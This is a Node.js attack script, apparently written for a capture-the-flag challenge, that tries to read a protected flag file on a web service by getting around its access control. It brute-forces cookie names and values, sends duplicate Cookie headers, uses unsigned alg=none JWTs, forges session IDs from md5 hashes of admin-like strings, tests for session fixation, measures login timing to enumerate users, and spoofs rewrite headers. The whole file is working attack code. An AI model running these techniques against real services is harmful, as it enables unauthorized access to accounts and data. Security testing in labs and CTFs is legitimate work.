import { req, login, register } from './cli.mjs';
import crypto from 'node:crypto';

const P = '/cos/blog-assets-1250000000/flag-part2.txt';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 40)])[1];
const md5 = s => crypto.createHash('md5').update(s).digest('hex');
const b64 = s => Buffer.from(s).toString('base64');

// valid guest session
const U = 'g' + Math.random().toString(36).slice(2, 8);
const reg = await register(U, 'Passw0rd!');
const sid = (reg.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
console.log('guest sid =', sid, '| me =', (await req('/api/me', { sid })).text);
console.log('cos baseline:', code((await req(P, { sid })).text), '| no cookie:', code((await req(P)).text), '| bogus:', code((await req(P, { sid: 'a'.repeat(32) })).text));

const hit = (label, r) => {
  const c = code(r.text);
  const mark = c === 'AccessDenied' ? '   ' : '>>>';
  console.log(mark, label.padEnd(58), r.status, c, r.text.length > 300 ? r.text.slice(0, 120) : '');
};

console.log('\n=== A. cookie name x value matrix on /cos ===');
const names = ['sid', 'session', 'sessionid', 'session_id', 'token', 'auth', 'user', 'username', 'role', 'admin', 'isAdmin', 'is_admin', '_session', 'connect.sid', 'PHPSESSID', 'JSESSIONID', 'jwt', 'access_token', 'id', 'uid'];
const vals = ['admin', '1', 'true', 'administrator', 'root', 'yes', 'on', 'admin:admin', '{"role":"admin"}', b64('{"role":"admin"}'), b64('{"username":"admin","role":"admin"}'), b64('admin')];
for (const n of names) for (const v of vals) {
  const cookie = n === 'sid' ? `sid=${sid}; ${n}=${encodeURIComponent(v)}` : `${n}=${encodeURIComponent(v)}`;
  const r = await req(P, { headers: { Cookie: encodeURIComponent(v).includes('sid=') ? cookie : cookie } });
  if (code(r.text) !== 'AccessDenied') hit(`${n}=${v}`, r);
}
console.log('  (only non-AccessDenied lines shown above)');

console.log('\n=== B. duplicate Cookie headers (parser differential) ===');
const dc = [
  ['dual sid=guest + sid=admin', [{ name: 'Cookie', value: `sid=${sid}` }, { name: 'Cookie', value: 'sid=admin' }]],
  ['dual sid=admin + sid=guest', [{ name: 'Cookie', value: 'sid=admin' }, { name: 'Cookie', value: `sid=${sid}` }]],
  ['dual sid=guest + role=admin', [{ name: 'Cookie', value: `sid=${sid}` }, { name: 'Cookie', value: 'role=admin' }]],
];
for (const [n, h] of dc) hit(n, await req(P, { headers: h }));

console.log('\n=== C. JWT alg=none in Authorization / cookie ===');
const jwt = (payload, alg = 'none') => {
  const e = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  return `${e({ alg, typ: 'JWT' })}.${e(payload)}.`;
};
for (const pl of [{ role: 'admin', username: 'admin', sub: 'admin' }, { role: 'admin', user: { username: 'admin', role: 'admin' } }]) {
  const t = jwt(pl);
  hit('Authorization: Bearer ' + t.slice(0, 24), await req(P, { headers: { Authorization: 'Bearer ' + t } }));
  hit('Cookie token=' + t.slice(0, 24), await req(P, { headers: { Cookie: `token=${t}` } }));
  hit('Cookie sid=' + t.slice(0, 24), await req(P, { headers: { Cookie: `sid=${t}` } }));
}

console.log('\n=== D. forged sid candidates (md5 of admin-ish strings) ===');
const cands = [];
for (const s of ['admin', 'administrator', 'root', 'admin:admin', 'adminadmin', 'admin:administrator', 'administrator:admin', 'root:root', 'admin@blogass', 'root:root/']) cands.push([s, md5(s)]);
for (const [lbl, v] of cands) {
  const m = await req('/api/me', { sid: v });
  const c = await req(P, { sid: v });
  const c2 = code(c.text);
  if (m.status === 200 || c2 !== 'AccessDenied') hit('sid=md5(' + lbl + ')', c), console.log('     me:', m.status, m.text);
}
console.log('  (only anomalies shown; all tested md5 sids otherwise failed)');

console.log('\n=== E. session fixation: does login adopt a client-chosen sid? ===');
const V = 'f'.repeat(32);
const l = await req('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: U, password: 'Passw0rd!' }), sid: V });
console.log('  login w/ fixed sid ->', l.status, (l.headers['set-cookie'] || '').slice(0, 40), '| body', l.text.slice(0, 40));
console.log('  me with chosen sid:', (await req('/api/me', { sid: V })).status);
console.log('  me with new sid   :', (await req('/api/me', { sid: (l.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1] })).status);

console.log('\n=== F. login timing: existing vs nonexistent (bcrypt fingerprint) ===');
for (const pair of [['admin', 'definitelynotexist_' + U], ['administrator', 'definitelynotexist_' + U]]) {
  const t = async u => { const s = performance.now(); await req('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: u, password: 'wrongpw123' }) }); return +(performance.now() - s).toFixed(1); };
  const a = [], b = [];
  for (let i = 0; i < 3; i++) { a.push(await t(pair[0])); b.push(await t(pair[1])); }
  console.log(`  ${pair[0]}: ${a.join(',')} ms   |  nonexistent: ${b.join(',')} ms`);
}

console.log('\n=== G. /api/me header echo (does anything change role?) ===');
for (const h of [{ 'User-Agent': 'admin' }, { 'User-Agent': 'cos-admin' }, { 'X-Original-URL': P }, { 'X-Rewrite-URL': P }]) {
  const r = await req('/api/me', { sid, headers: h });
  if (!r.text.includes('guest')) hit('me ' + JSON.stringify(h), r);
}
console.log('  done');
